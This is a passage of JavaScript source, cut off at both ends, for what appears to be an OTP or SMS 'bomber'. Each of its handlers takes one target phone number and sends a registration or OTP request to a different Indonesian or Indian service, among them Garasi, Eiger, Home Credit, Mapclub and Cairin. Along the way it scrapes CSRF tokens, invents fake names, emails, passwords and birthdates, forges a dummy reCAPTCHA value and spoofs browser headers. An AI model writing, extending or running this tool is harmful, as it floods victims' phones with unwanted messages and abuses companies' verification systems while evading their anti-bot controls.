                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = raw;
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw.substring(1);
                    } else {
                        formattedPhone = raw;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';
                    let csrfToken = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const getResp = await fetchApi('https://member.cmkclub.com/validate-mobile-number', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
                            'accept-language': 'id-ID,id;q=0.9',
                            'user-agent': userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let csrfMatch = html.match(/<input[^>]*name="csrfmiddlewaretoken"[^>]*value="([^"]+)"/);
                    if (!csrfMatch) {
                        csrfMatch = html.match(/name="csrfmiddlewaretoken"\s+value="([^"]+)"/);
                    }
                    if (csrfMatch) csrfToken = csrfMatch[1];

                    const formData = new URLSearchParams();
                    formData.append('csrfmiddlewaretoken', csrfToken);
                    formData.append('mobile_number', formattedPhone);

                    return fetchApi('https://member.cmkclub.com/validate-mobile-number', {
                        method: 'POST',
                        headers: {
                            'authority': 'member.cmkclub.com',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
                            'accept-language': 'id-ID,id;q=0.9',
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://member.cmkclub.com',
                            'referer': 'https://member.cmkclub.com/validate-mobile-number',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'cookie': getCookieString()
                        },
                        body: formData.toString()
                    });
                }, (data, response) => response?.status === 302)
            },

            // GARASI
            {
                name: 'GARASI',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';
                    let xsrfToken = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const password = generateRandomPassword();

                    const getResp = await fetchApi('https://garasi.id/account/register', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent
                        }
                    });
                    updateCookies(getResp);

                    const xsrfMatch = cookieJar.match(/XSRF-TOKEN=([^;]+)/);
                    if (xsrfMatch) xsrfToken = xsrfMatch[1];

                    return fetchApi('https://garasi.id/api/users/register/whatsapp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'frontend-mode': 'csr',
                            'frontend-version': '1819',
                            'origin': 'https://garasi.id',
                            'referer': 'https://garasi.id/account/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'x-xsrf-token': xsrfToken,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            tnc_privacy_confirmation: true,
                            username: formattedPhone,
                            password: password
                        })
                    });
                }, (data) => {
                    if (data?.error?.message?.includes('OTP')) return true;
                    return data?.success === true;
                })
            },

            // EIGER
            {
                name: 'EIGER',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('0')) {
                        formattedPhone = '62' + raw.substring(1);
                    } else if (raw.startsWith('62')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '62' + raw;
                    }

                    const formattedPhoneOtp = '+' + formattedPhone;
                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const randomStr = Array.from({ length: 12 }, () => 'abcdefghijklmnopqrstuvwxyz0123456789' [Math.floor(Math.random() * 36)]).join('');
                    const randomEmail = 'user' + randomStr + '@gmail.com';
                    const randomName = Array.from({ length: 8 }, () => 'abcdefghijklmnopqrstuvwxyz' [Math.floor(Math.random() * 26)]).join('');
                    const randomPassword = randomName.charAt(0).toUpperCase() + randomName.slice(1) + '123@';

                    await fetchApi('https://careloyalty.eigerindo.co.id/api/v1/register', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'content-type': 'application/json',
                            'user-agent': userAgent,
                            'origin': 'https://careloyalty.eigerindo.co.id',
                            'referer': 'https://careloyalty.eigerindo.co.id/',
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            name: randomName,
                            email: randomEmail,
                            mobile_phone: formattedPhone,
                            password: randomPassword,
                            password_confirmation: randomPassword,
                            accept_privacy_policy: true,
                            'g-recaptcha-response': '',
                            type: 'web'
                        })
                    });

                    return fetchApi('https://careloyalty.eigerindo.co.id/api/v1/otp/send', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'content-type': 'application/json',
                            'user-agent': userAgent,
                            'origin': 'https://careloyalty.eigerindo.co.id',
                            'referer': 'https://careloyalty.eigerindo.co.id/',
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            mobile_phone: formattedPhoneOtp,
                            via: 'whatsapp'
                        })
                    });
                }, (data) => data?.code === 200 || data?.message === 'success')
            },

            // SBESYS
            {
                name: 'SBESYS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('0')) {
                        formattedPhone = '62' + raw.substring(1);
                    } else if (raw.startsWith('62')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '62' + raw;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';

                    const sessionResp = await fetchApi('https://www.sbesys.in/members/index.php', {
                        headers: { 'user-agent': userAgent }
                    });

                    cookieJar = parseCookies(sessionResp, cookieJar, false);

                    const formData = new URLSearchParams();
                    formData.append('mobile_number', formattedPhone);

                    return fetchApi('https://www.sbesys.in/members/whatsapp_verification.php', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://www.sbesys.in',
                            'referer': 'https://www.sbesys.in/members/index.php',
                            'user-agent': userAgent,
                            'cookie': cookieJar
                        },
                        body: formData.toString()
                    });
                }, () => true)
            },

            // LIFEGURUKUL
            {
                name: 'LIFEGURUKUL',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw.substring(1);
                    } else {
                        formattedPhone = raw;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';
                    let csrfToken = '';
                    let hiddenToken = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const checkoutUrl = 'https://www.lifegurukul.app/checkout/eyJpdiI6IlNXMWxVWFVRR2FYRlMwNTBhQnVVK2c9PSIsInZhbHVlIjoiRHpabExmSndRWGJadkRtay9XS2JZQT09IiwibWFjIjoiZjdhYjE0MTljNzNhZGQ4Zjg4MmUxOGZkNTY1YTI4YzhjZmVhZGFiODQzMjY3M2E4YWY2OTUzYjJmM2NiNTQxOCIsInRhZyI6IiJ9/0/0';

                    const getResp = await fetchApi(checkoutUrl, {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();

                    let csrfMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    if (csrfMatch) csrfToken = csrfMatch[1];

                    let tokenMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                    if (tokenMatch) hiddenToken = tokenMatch[1];

                    if (!hiddenToken && csrfToken) hiddenToken = csrfToken;
                    if (!csrfToken) csrfToken = 'MqMWOzW6FwsPSjW6ARZyiTqoIU02CdUvxcwgGbXa';
                    if (!hiddenToken) hiddenToken = csrfToken;

                    const formData = new URLSearchParams();
                    formData.append('_token', hiddenToken);
                    formData.append('country_id', '102');
                    formData.append('mobile', formattedPhone);
                    formData.append('deviceId', '');
                    formData.append('is_whatsapp', '1');

                    return fetchApi('https://www.lifegurukul.app/learner', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.lifegurukul.app',
                            'referer': checkoutUrl,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'x-csrf-token': csrfToken,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': getCookieString()
                        },
                        body: formData.toString()
                    });
                }, (data) => data?.success === 'OTP Sent' || data?.success === true)
            },

            // HOMECREDIT
            {
                name: 'HOMECREDIT',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = raw;
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw.substring(1);
                    } else {
                        formattedPhone = raw;
                    }

                    function randomDigits(length) {
                        let result = '';
                        for (let i = 0; i < length; i++) {
                            result += Math.floor(Math.random() * 10);
                        }
                        return result;
                    }

                    function randomBirthdate() {
                        const year = Math.floor(Math.random() * 46) + 1960;
                        const month = String(Math.floor(Math.random() * 12) + 1).padStart(2, '0');
                        const day = String(Math.floor(Math.random() * 28) + 1).padStart(2, '0');
                        return `${year}-${month}-${day}`;
                    }

                    function randomFingerprint() {
                        const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
                        let result = '';
                        for (let i = 0; i < 16; i++) {
                            result += chars[Math.floor(Math.random() * chars.length)];
                        }
                        return result;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';
                    let csrfToken = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const birthdate = randomBirthdate();
                    const pin = randomDigits(6);
                    const fingerprint = randomFingerprint();

                    const getResp = await fetchApi('https://accounts.homecredit.co.id/credstore-fe/services/register', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
                            'accept-language': 'id-ID,id;q=0.9',
                            'user-agent': userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let csrfMatch = html.match(/<input[^>]*name="CSRFToken"[^>]*value="([^"]+)"/);
                    if (csrfMatch) csrfToken = csrfMatch[1];
                    if (!csrfMatch) {
                        csrfMatch = html.match(/name="CSRFToken"\s+value="([^"]+)"/);
                        if (csrfMatch) csrfToken = csrfMatch[1];
                    }
                    if (!csrfToken) {
                        csrfToken = Array.from({ length: 32 }, () => 'abcdefghijklmnopqrstuvwxyz0123456789' [Math.floor(Math.random() * 36)]).join('');
                    }

                    const formData = new URLSearchParams();
                    formData.append('phone', formattedPhone);
                    formData.append('dateOfBirth', birthdate);
                    formData.append('pin', pin);
                    formData.append('otpResend', 'false');
                    formData.append('appsflyerId', '');
                    formData.append('advertisingId', '');
                    formData.append('browserFingerprint', fingerprint);
                    formData.append('consentNew', 'true');

                    return fetchApi('https://accounts.homecredit.co.id/credstore-fe/services/do/register?', {
                        method: 'POST',
                        headers: {
                            'authority': 'accounts.homecredit.co.id',
                            'accept': '*/*',
                            'accept-language': 'id-ID,id;q=0.9',
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://accounts.homecredit.co.id',
                            'referer': 'https://accounts.homecredit.co.id/credstore-fe/services/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': getCookieString()
                        },
                        body: formData.toString()
                    });
                }, (data) => data?.otpPhone !== undefined || data?.otpExpired !== undefined)
            },

            // MAPCLUB
            {
                name: 'MAPCLUB',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    let prefix = '62';
                    if (raw.startsWith('62')) {
                        formattedPhone = raw;
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw.substring(1);
                    } else {
                        formattedPhone = raw;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const homeResp = await fetchApi('https://www.mapclub.com/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
                            'accept-language': 'id-ID,id;q=0.9',
                            'user-agent': userAgent
                        }
                    });
                    updateCookies(homeResp);

                    const tokenResp = await fetchApi('https://beryllium.mapclub.com/api/auth/token', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': 'id-ID',
                            'client-platform': 'WEB',
                            'client-timestamp': String(Date.now()),
                            'content-type': 'application/json',
                            'origin': 'https://www.mapclub.com',
                            'referer': 'https://www.mapclub.com/',
                            'user-agent': userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({})
                    });

                    const tokenData = await tokenResp.json();
                    const token = tokenData?.data?.[0]?.accessToken;

                    return fetchApi('https://beryllium.mapclub.com/api/member/registration/sms/otp?channel=WHATSAPP', {
                        method: 'POST',
                        headers: {
                            'authority': 'beryllium.mapclub.com',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': 'in-ID',
                            'authorization': `Bearer ${token}`,
                            'client-platform': 'WEB',
                            'client-timestamp': String(Date.now()),
                            'content-type': 'application/json',
                            'origin': 'https://www.mapclub.com',
                            'referer': 'https://www.mapclub.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            account: formattedPhone,
                            prefix: prefix
                        })
                    });
                }, (data) => data?.success === true)
            },

            // DREAMDUBAI
            {
                name: 'DREAMDUBAI',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('0')) {
                        formattedPhone = raw.substring(1);
                    } else if (raw.startsWith('62')) {
                        formattedPhone = raw.substring(2);
                    } else if (raw.startsWith('+62')) {
                        formattedPhone = raw.substring(3);
                    } else {
                        formattedPhone = raw;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36';

                    const formData = new URLSearchParams();
                    formData.append('phoneNumber', formattedPhone);
                    formData.append('countryCode', '+62');
                    formData.append('isApp', 'false');
                    formData.append('mode', 'sms');

                    return fetchApi('https://www.dreamdubai.com/send-sms-web', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.dreamdubai.com',
                            'referer': 'https://www.dreamdubai.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'x-requested-with': 'XMLHttpRequest'
                        },
                        body: formData.toString()
                    });
                }, (data) => data?.success === true)
            },

            // GENERASIMAJU
            {
                name: 'GENERASIMAJU',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    const csrfToken = '28672ee969f910eb7e126b70645386d8dd695dc4';
                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    function randomName(length = 6) {
                        return Array.from({ length }, () => 'abcdefghijklmnopqrstuvwxyz' [Math.floor(Math.random() * 26)]).join('');
                    }

                    function randomChildDob() {
                        const year = Math.floor(Math.random() * 12) + 2014;
                        const month = String(Math.floor(Math.random() * 12) + 1).padStart(2, '0');
                        const day = String(Math.floor(Math.random() * 28) + 1).padStart(2, '0');
                        return `${day}-${month}-${year}`;
                    }

                    function generateUUID() {
                        return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
                            const r = Math.random() * 16 | 0;
                            return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                        });
                    }

                    const firstName = randomName(6) + randomName(2);
                    const password = generateRandomPassword();
                    const motherStatus = '10';
                    const ispregnant = 'N';
                    const pregnancyweek = '';
                    const childrenDob = randomChildDob();
                    const isonpregnancyprogram = 'N';
                    const traceparent = `00-${generateUUID().replace(/-/g, '')}-${generateUUID().replace(/-/g, '').slice(0, 16)}-01`;

                    const getResp = await fetchApi('https://www.generasimaju.co.id/klub-generasi-maju/register', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'user-agent': userAgent
                        }
                    });
                    updateCookies(getResp);

                    const tokenFormData = new URLSearchParams();
                    tokenFormData.append('phone_number', formattedPhone);
                    tokenFormData.append('prefix', 'registration');

                    const tokenResp = await fetchApi('https://www.generasimaju.co.id/klub-generasi-maju/auth/token/request', {
                        method: 'POST',
                        headers: {
                            'authority': 'www.generasimaju.co.id',
                            'accept': 'Application/json',
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.generasimaju.co.id',
                            'referer': 'https://www.generasimaju.co.id/klub-generasi-maju/register',
                            'user-agent': userAgent,
                            'x-csrf-token': csrfToken,
                            'x-requested-with': 'XMLHttpRequest',
                            'traceparent': traceparent,
                            'cookie': getCookieString()
                        },
                        body: tokenFormData.toString()
                    });

                    const tokenData = await tokenResp.json();
                    const authToken = tokenData?.data || tokenData?.auth_token;

                    const registerFormData = new URLSearchParams();
                    registerFormData.append('firstname', firstName);
                    registerFormData.append('msisdn', formattedPhone);
                    registerFormData.append('password', password);
                    registerFormData.append('mother_status', motherStatus);
                    registerFormData.append('ispregnant', ispregnant);
                    registerFormData.append('pregnancyweek', pregnancyweek);
                    registerFormData.append('isonpregnancyprogram', isonpregnancyprogram);
                    registerFormData.append('children_dob', childrenDob);
                    registerFormData.append('is_code_refferal_event_code', '');
                    registerFormData.append('refferal_code_event_code', '');
                    registerFormData.append('auth_token', authToken);
                    registerFormData.append('auth_token_prefix', 'registration');

                    return fetchApi('https://www.generasimaju.co.id/klub-generasi-maju/register', {
                        method: 'POST',
                        headers: {
                            'authority': 'www.generasimaju.co.id',
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.generasimaju.co.id',
                            'referer': 'https://www.generasimaju.co.id/klub-generasi-maju/register',
                            'user-agent': userAgent,
                            'x-csrf-token': csrfToken,
                            'x-requested-with': 'XMLHttpRequest',
                            'traceparent': traceparent,
                            'cookie': getCookieString()
                        },
                        body: registerFormData.toString()
                    });
                }, (data) => data?.status === 200 || data?.redirect_to?.includes('otp'))
            },

            // NUTRISHOP
            {
                name: 'NUTRISHOP',
                handler: createApiHandler(async () => {
                    let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');
                    if (cleanPhoneNumber.startsWith('0')) {
                        cleanPhoneNumber = '62' + cleanPhoneNumber.substring(1);
                    }
                    if (!cleanPhoneNumber.startsWith('62')) {
                        cleanPhoneNumber = '62' + cleanPhoneNumber;
                    }


                    return fetchApi('https://shop-api.daninaportal.id/v1/account/otp', {
                        method: 'POST',
                        headers: {
                            'authority': 'shop-api.daninaportal.id',
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.nutrishop.co.id',
                            'referer': 'https://www.nutrishop.co.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({ phone: cleanPhoneNumber })
                    });
                }, (data) => data?.status?.success === true)
            },

            // CAIRIN
            {
                name: 'CAIRIN',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    const userImei = Array.from({ length: 8 }, () =>
                        'abcdefghijklmnopqrstuvwxyz0123456789' [Math.floor(Math.random() * 36)]
                    ).join('');

                    return fetchApi(`https://app.cairin.id/v1/app/sms/sendCaptcha?phone=${formattedPhone}&type=registry&userImei=${userImei}&clientType=H5&haveImageCode=0&fileName=null&imageCode=null&verifySend=true`, {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'origin': 'https://h5.cairin.id',
                            'referer': 'https://h5.cairin.id/',
                            'user-agent': profile.userAgent,
                            'platform': 'h5',
                            'locale': 'yn',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform
                        }
                    });
                }, (data) => data?.code === '0')
            },

            // SWEEDU
            {
                name: 'SWEEDU',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('0')) {
                        formattedPhone = raw.substring(1);
                    } else if (raw.startsWith('62')) {
                        formattedPhone = raw.substring(2);
                    } else if (raw.startsWith('+62')) {
                        formattedPhone = raw.substring(3);
                    } else {
                        formattedPhone = raw;
                    }

                    const randomStr = Array.from({ length: 8 }, () =>
                        'abcdefghijklmnopqrstuvwxyz0123456789' [Math.floor(Math.random() * 36)]
                    ).join('');
                    const randomName = `user${randomStr}`;
                    const randomEmail = `${randomName}${Math.floor(Math.random() * 9000 + 1000)}@gmail.com`;

                    const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
                    let dummyRecaptcha = '0cAFcWeA';
                    for (let i = 0; i < 300; i++) {
                        dummyRecaptcha += chars[Math.floor(Math.random() * chars.length)];
                        if (i % 50 === 49 && i < 299) dummyRecaptcha += '_';
                    }

                    const formData = new URLSearchParams();
                    formData.append('checkbox', 'student');
                    formData.append('checkboxs_old', 'student');
                    formData.append('name', randomName);
                    formData.append('email', '');
                    formData.append('autocomplete', randomEmail.split('@')[0]);
                    formData.append('countrycode_old', '62');
                    formData.append('countrycode', '62');
                    formData.append('phone', formattedPhone);
                    formData.append('referralcode', '');
                    formData.append('first', '');
                    formData.append('second', '');
                    formData.append('third', '');
                    formData.append('fourth', '');
                    formData.append('fifth', '');
                    formData.append('sixth', '');
                    formData.append('password', '');
                    formData.append('cpassword', '');
                    formData.append('cpassmanual', 'yes');
                    formData.append('terms', '1');
                    formData.append('g-recaptcha-response', dummyRecaptcha);
                    formData.append('fsrc', 'drct');
                    formData.append('e_id', '0');
                    formData.append('otpsend_status', 'no');
                    formData.append('otpchk_status', 'no');
                    formData.append('action', 'send_otp');
                    formData.append('fcm', '');
                    formData.append('digisy_sch', 'sch_008076');
                    formData.append('latitude', '');
                    formData.append('longitude', '');

                    return fetchApi('https://sweedu.in/app/global_login/action_layer.php', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://sweedu.in',
                            'referer': 'https://sweedu.in/app/global_login/digi_signup.php?digisy_sch=sch_008076&schoolid=sch_008076',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest'
                        },
                        body: formData.toString()
                    });
                }, (data, response) => {
                    if (response && response.status === 200) return true;
                    return data?.success === true;
                })
            },

            // ONEBEAN
            {
                name: 'ONEBEAN',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    const keyBytes = new TextEncoder().encode('8080808080808080');
                    const ivBytes = new TextEncoder().encode('8080808080808080');
                    const timestamp = Date.now().toString();
                    const plaintext = `${formattedPhone}:${timestamp}`;

                    const cryptoKey = await crypto.subtle.importKey(
                        'raw',
                        keyBytes, { name: 'AES-CBC' },
                        false,
                        ['encrypt']
                    );

                    const encoded = new TextEncoder().encode(plaintext);
                    const padded = new Uint8Array(encoded.length + (16 - encoded.length % 16));
                    padded.set(encoded);
                    for (let i = encoded.length; i < padded.length; i++) {
                        padded[i] = 16 - (encoded.length % 16);
                    }

                    const encrypted = await crypto.subtle.encrypt({ name: 'AES-CBC', iv: ivBytes },
                        cryptoKey,
                        padded
                    );

                    const xsat = btoa(String.fromCharCode(...new Uint8Array(encrypted)));

                    const randomName = Array.from({ length: 8 }, () =>
                        'abcdefghijklmnopqrstuvwxyz' [Math.floor(Math.random() * 26)]
                    ).join('');
                    const randomEmail = Array.from({ length: 10 }, () =>
                        'abcdefghijklmnopqrstuvwxyz0123456789' [Math.floor(Math.random() * 36)]
                    ).join('') + '@gmail.com';
                    const password = generateRandomPassword();


                    const registerForm = new URLSearchParams();
                    registerForm.append('registerModel[first_name]', randomName);
                    registerForm.append('registerModel[last_name]', '');
                    registerForm.append('registerModel[email]', randomEmail);
                    registerForm.append('registerModel[phone]', formattedPhone);
                    registerForm.append('registerModel[otp]', '');
                    registerForm.append('registerModel[gender]', '');
                    registerForm.append('registerModel[date_of_birth]', '');
                    registerForm.append('registerModel[IsAddressRequired]', 'false');
                    registerForm.append('registerModel[address]', '');
                    registerForm.append('registerModel[additional_address]', '');
                    registerForm.append('registerModel[city]', '');
                    registerForm.append('registerModel[zip]', '');
                    registerForm.append('registerModel[country_code]', '');
                    registerForm.append('registerModel[country]', '');
                    registerForm.append('registerModel[state]', '');
                    registerForm.append('registerModel[password]', password);
                    registerForm.append('registerModel[verify_password]', password);
                    registerForm.append('registerModel[pin]', '');
                    registerForm.append('registerModel[verify_pin]', '');

                    const registerResp = await fetchApi('https://onebean.id/services/liquid/Register', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://onebean.id',
                            'referer': 'https://onebean.id/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
